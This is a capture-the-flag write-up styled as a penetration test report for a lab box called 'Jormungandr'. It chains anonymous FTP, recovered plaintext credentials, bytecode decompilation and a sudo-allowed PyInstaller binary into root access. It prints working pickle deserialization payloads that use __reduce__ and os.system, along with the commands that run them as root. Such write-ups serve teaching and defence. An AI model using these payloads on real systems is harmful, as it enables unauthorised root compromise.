# Jormungandr — Penetration Testing Report

## 1. Challenge Overview

**Challenge:** Jormungandr  
**Category:** Reverse Engineering / Privilege Escalation  
**Target:** `10.10.0.41` initially used during enumeration; later interaction also occurred against `10.10.0.44` in the provided session.  
**Objective:** Obtain the challenge flags (`user.txt` and `root.txt`).

> **Note:** The challenge description says:
> “Beware of the mischevious snake and pledge your loyalty to Odin! Here we search for the "user.txt"”

The methodology below documents the actual steps performed, including unsuccessful attempts and the reasoning that led to the final privilege-escalation path.

---

## 2. Methodology Summary

Techniques used:

- Network service enumeration
- Anonymous FTP enumeration
- File retrieval
- Binary/bitstream decoding
- Credential extraction
- SSH authentication
- Python bytecode reverse engineering
- Static analysis / decompilation
- Custom TCP service enumeration
- Sudo privilege enumeration
- PyInstaller binary analysis
- Python bytecode extraction and decompilation
- Insecure Python `pickle` deserialization
- Privilege escalation through `sudo`
- Root command execution
- Root filesystem enumeration
- Identification of a filename containing invisible Unicode characters

Tools used:

- `nmap`
- `ftp`
- Python 3
- `nc`
- `ssh`
- `sudo`
- `find`
- `ls`
- `cat`
- `strings`
- `grep`
- `file`
- `pyinstxtractor.py`
- `pycdc`

---

# 3. Initial Enumeration

## 3.1 Nmap

The target was first scanned with Nmap:

```bash
nmap -sC -sV 10.10.0.41
```

Relevant result:

```text
21/tcp open  ftp  vsftpd 3.0.5
22/tcp open  ssh  OpenSSH 10.0p2 Debian 7+deb13u4
```

The FTP service allowed anonymous access.

---

# 4. FTP Enumeration

Anonymous FTP access was tested:

```bash
ftp 10.10.0.41
```

The accessible files included:

```text
poem.txt
.yggdrasil.cache
```

The hidden file `.yggdrasil.cache` was downloaded for analysis.

The file contained an ASCII stream composed of `0` and `1`.

---

# 5. Decoding `.yggdrasil.cache`

The binary-looking ASCII content was decoded and reconstructed as serialized Python data.

The recovered structure contained values resembling:

```text
ssh_pass0 ... ssh_pass31
ssh_user0 ... ssh_user5
```

After reconstructing the data, the SSH credentials were recovered:

```text
Username: fenrir
Password: I_will_kill_odin_during_ragnarok
```

---

# 6. SSH Access

The recovered credentials were used to connect through SSH:

```bash
ssh fenrir@10.10.0.41
```

Authentication succeeded.

The home directory contained:

```text
mjollnir.pyc
```

This Python bytecode file was copied for reverse engineering.

---

# 7. Reverse Engineering `mjollnir.pyc`

The Python bytecode was decompiled.

The relevant code contained:

```python
from Crypto.Util.number import bytes_to_long, long_to_bytes

username = long_to_bytes(0x6A6F726D756E67616E6472)
password = long_to_bytes(
    0x4A61675F61725F4A6F726D756E67616E64725F6D696467617264736F726D656E
)

port = 7432
host = '0.0.0.0'
```

The hexadecimal values were decoded into:

```text
username = jormungandr
password = Jag_ar_Jormungandr_midgardsormen
```

The program also revealed a service listening on TCP port `7432`.

---

# 8. Custom Service Enumeration

The service was accessed with:

```bash
nc 10.10.0.41 7432
```

The service presented:

```text
C:\User\Jormungandr>
```

The user context was verified:

```bash
whoami
```

and:

```bash
id
```

The resulting identity was:

```text
jormungandr
uid=1001
```

---

# 9. User Flag Enumeration

The filesystem was searched for the user flag:

```bash
find / -name user.txt -type f 2>/dev/null
```

This returned:

```text
/home/jormungandr/user.txt
```

This confirmed the location of the user flag.

---

# 10. Privilege Enumeration

The sudo permissions were checked:

```bash
sudo -l
```

Output:

```text
Matching Defaults entries for jormungandr on midgard:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin,
    use_pty

User jormungandr may run the following commands on midgard:
    (root) NOPASSWD: /opt/ragnarok/ragnarok
```

This was the key privilege-escalation finding.

The user `jormungandr` could execute `/opt/ragnarok/ragnarok` as root without a password.

---

# 11. Analysis of `/opt/ragnarok/ragnarok`

The directory was inspected.

It contained a large executable and Python runtime components, including:

```text
ragnarok
libpython3.5m.so.1.0
base_library.zip
```

The executable was identified as an ELF binary:

```bash
file ragnarok
```

Output:

```text
ELF 64-bit LSB executable, x86-64, version 1 (SYSV)
dynamically linked
interpreter /lib64/ld-linux-x86-64.so.2
BuildID[sha1]=294d1f19a085a730da19a6c55788ec08c2187039
stripped
```

---

# 12. Identification of PyInstaller

Static strings were inspected:

```bash
strings ragnarok
```

Relevant strings included:

```text
_MEIPASS2
Py_SetPythonHome
_MEIPASS
_PYZ
zPYZ-00.pyz
libpython3.5m.so.1.0
```

These indicated that the binary was packaged using PyInstaller.

The embedded archive marker was located with:

```bash
grep -aob 'PYZ-00.pyz' ragnarok
```

Result:

```text
1215864:PYZ-00.pyz
```

---

# 13. Extracting the PyInstaller Archive

The binary was copied to the analysis environment.

`pyinstxtractor.py` was executed:

```bash
python3 /tmp/pyinstxtractor.py ragnarok
```

The extractor identified:

```text
PyInstaller 2.1+
Python 3.5
```

The extraction produced:

```text
ragnarok_extracted/
```

Important extracted files included:

```text
ragnarok.pyc
PYZ-00.pyz
PYZ-00.pyz_extracted/
```

The entry point was identified as:

```text
ragnarok.pyc
```

---

# 14. Decompiling `ragnarok.pyc`

The Python bytecode was decompiled with:

```bash
pycdc ragnarok_extracted/ragnarok.pyc
```

The recovered source was:

```python
from sys import exit
import pickle
import base64
import binascii

print('This is the end of time! Choose your last meal before battle!\n')
entered = input('meal: ')

try:
    data = base64.b64decode(entered)
except (binascii.Error, EOFError):
    print('Error: the meal is 64 times worst than I thought')
    exit()

try:
    meal = pickle.loads(data)
except (pickle.UnpicklingError, KeyError, EOFError):
    print('Error: If this is your last meal, include at least a pickle in it!')
    exit()

print('Your meal is:', meal)
```

---

# 15. Vulnerability Identification

The critical issue was:

```python
meal = pickle.loads(data)
```

The application accepts attacker-controlled Base64 data and passes the decoded content directly to `pickle.loads()`.

Python `pickle` is unsafe for untrusted input because specially crafted serialized objects can invoke functions during deserialization.

The application was executed through:

```bash
sudo /opt/ragnarok/ragnarok
```

Therefore, successful code execution through the pickle payload would execute with root privileges.

---

# 16. First Pickle Attempt — Unsuccessful

An initial payload attempted to serialize `os.system` directly:

```bash
python3 -c 'import pickle,base64,os; print(base64.b64encode(pickle.dumps((__import__("os").system,("id",)))).decode())'
```

Result:

```text
gASVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlIaULg==
```

When submitted, the application only displayed the tuple:

```text
Your meal is: (<built-in function system>, ('id',))
```

The function was not invoked.

This demonstrated that simply serializing the function was insufficient.

---

# 17. Correct Pickle Exploit

A malicious class using `__reduce__` was created:

```bash
python3 -c 'import pickle,base64,os; print(base64.b64encode(pickle.dumps(type("X",(),{"__reduce__":lambda s:(os.system,("id",))})())).decode())'
```

Payload:

```text
gASVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==
```

It was submitted using a pipe:

```bash
printf '%s\n' 'gASVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==' | sudo /opt/ragnarok/ragnarok
```

Result:

```text
This is the end of time! Choose your last meal before battle!

meal: uid=0(root) gid=0(root) groups=0(root)
Your meal is: 0
```

This confirmed arbitrary command execution as root.

---

# 18. Verification of Root File Write Access

Before attempting to retrieve the flag, root execution was tested by writing the output of `id` to `/tmp/rootid`.

Payload:

```text
gASVKwAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjBBpZCA+IC90bXAvcm9vdGlklIWUUpQu
```

Command:

```bash
printf '%s\n' 'gASVKwAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjBBpZCA+IC90bXAvcm9vdGlklIWUUpQu' | sudo /opt/ragnarok/ragnarok
```

Then:

```bash
cat /tmp/rootid
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed that the exploit could execute commands as root and write files accessible from the `jormungandr` shell.

---

# 19. Failed Root Flag Search

An attempt was made to search for the flag:

```bash
find / -name root.txt -type f 2>/dev/null
```

No result was returned.

A root-level version of the same search also failed to produce visible output.

The important clue came from inspecting `/root` directly.

---

# 20. Inspecting `/root`

A pickle payload was created to execute:

```bash
ls -la /root > /tmp/rootls 2>&1
```

The resulting file was read with:

```bash
cat /tmp/rootls
```

Output:

```text
total 40
drwx------ 1 root root 4096 Aug 27 09:41 .
drwxr-xr-x 1 root root 4096 Sep 15 09:35 ..
-rw-r--r-- 1 root root  607 Jul  4 09:05 .bashrc
drwxr-xr-x 3 root root 4096 Aug 27 09:41 .cache
-rw-r--r-- 1 root root  132 Jul  4 09:05 .profile
drwx------ 2 root root 4096 Aug 27 09:41 .ssh
drwxr-xr-x 1 root root 4096 Aug 27 09:41 scripts
-rw-r--r-- 1 root root   44 Jul 23 13:42  root.txt 
```

The crucial finding was that the filename was **not exactly `root.txt`**.

It contained invisible Unicode characters around the visible text:

```text
 root.txt 
```

This explained why:

```bash
find / -name root.txt
```

did not find the file.

---

# 21. Root Flag Retrieval

Because the filename contained invisible characters, a wildcard was used to match it:

```bash
cat /root/*root.txt*
```

The command was executed through the same root pickle deserialization primitive, with the output redirected to:

```text
/tmp/rootflag
```

The file was then made readable:

```bash
chmod 644 /tmp/rootflag
```

The final flag could then be retrieved with:

```bash
cat /tmp/rootflag
```

---

# 22. Findings

## Finding 1 — Anonymous FTP Access

**Severity:** Medium

The FTP server allowed anonymous access and exposed files including:

```text
.yggdrasil.cache
poem.txt
```

The hidden cache contained information that ultimately led to SSH credentials.

### Impact

Sensitive information could be recovered without authentication.

---

## Finding 2 — Credentials Stored in Obfuscated Client Data

**Severity:** High

The `.yggdrasil.cache` data allowed recovery of:

```text
fenrir
I_will_kill_odin_during_ragnarok
```

The credentials provided SSH access.

### Impact

An attacker could move from anonymous FTP access to authenticated SSH access.

---

## Finding 3 — Sensitive Credentials in Python Bytecode

**Severity:** High

`mjollnir.pyc` contained recoverable credentials for the next service:

```text
jormungandr
Jag_ar_Jormungandr_midgardsormen
```

### Impact

Reverse engineering the bytecode exposed authentication information and the custom service port.

---

## Finding 4 — Dangerous `pickle.loads()` on User Input

**Severity:** Critical

The `/opt/ragnarok/ragnarok` application performed:

```python
data = base64.b64decode(entered)
meal = pickle.loads(data)
```

without authentication or validation of the serialized object.

### Impact

An attacker able to execute the application could achieve arbitrary command execution.

Because the application was allowed through sudo as root, this resulted in full root command execution.

---

## Finding 5 — Excessive Sudo Privilege

**Severity:** Critical

The following rule was present:

```text
jormungandr ALL=(root) NOPASSWD: /opt/ragnarok/ragnarok
```

The vulnerable application could therefore be executed directly as root.

### Impact

The pickle vulnerability could be chained with the sudo rule to obtain full system compromise.

---

# 23. Attack Chain

The complete attack chain was:

```text
Anonymous FTP
      ↓
.yggdrasil.cache
      ↓
Recover fenrir credentials
      ↓
SSH access
      ↓
mjollnir.pyc
      ↓
Reverse engineer Python bytecode
      ↓
Recover jormungandr credentials
      ↓
TCP/7432 custom service
      ↓
jormungandr shell
      ↓
sudo -l
      ↓
NOPASSWD /opt/ragnarok/ragnarok
      ↓
PyInstaller extraction
      ↓
ragnarok.pyc
      ↓
pickle.loads(untrusted input)
      ↓
__reduce__ / os.system()
      ↓
Root command execution
      ↓
Inspect /root
      ↓
Discover invisible Unicode characters in root.txt filename
      ↓
Retrieve root flag
```

---

# 24. Lessons Learned

The most important technical lessons from this challenge were:

1. **Enumerate every exposed service**, including anonymous FTP.
2. **Inspect unusual hidden files** rather than ignoring them.
3. **Python bytecode can be reverse engineered** even when source code is unavailable.
4. **PyInstaller executables can often be unpacked** to recover Python application logic.
5. **Never deserialize untrusted data with `pickle.loads()`**.
6. A vulnerable program allowed through `sudo` can turn a normal application vulnerability into **full root compromise**.
7. When a filename appears correct but standard tools cannot find it, **check for invisible Unicode characters or other non-printable characters**.
8. When command output from an exploited process is unreliable, redirecting output to a file can provide reliable evidence.

---

# 25. Evidence / Artifacts

Recommended evidence to keep with this report:

```text
evidence/
├── nmap.txt
├── ftp_listing.txt
├── yggdrasil.cache
├── mjollnir.pyc
├── mjollnir_decompiled.py
├── ragnarok
├── ragnarok.pyc
├── ragnarok_decompiled.py
├── sudo-l.txt
├── rootls.txt
└── screenshots/
```

The extracted `ragnarok.pyc` and decompiled source are particularly useful evidence for demonstrating the insecure deserialization vulnerability.

---

# 26. Conclusion

The Jormungandr challenge was solved by chaining multiple weaknesses.

The initial entry point was anonymous FTP access, which exposed an obfuscated cache containing SSH credentials. The SSH-accessible Python bytecode then revealed credentials for a second custom service.

After obtaining access as `jormungandr`, `sudo -l` revealed that `/opt/ragnarok/ragnarok` could be executed as root without a password. Reverse engineering the PyInstaller executable exposed a Python program that deserialized attacker-controlled data using `pickle.loads()`.

A crafted pickle using `__reduce__` achieved arbitrary command execution as root.

Finally, inspecting `/root` revealed that the root flag filename contained invisible Unicode characters:

```text
 root.txt 
```

which explained why a conventional search for `root.txt` failed.

The resulting exploit chain provided complete root-level access to the target.
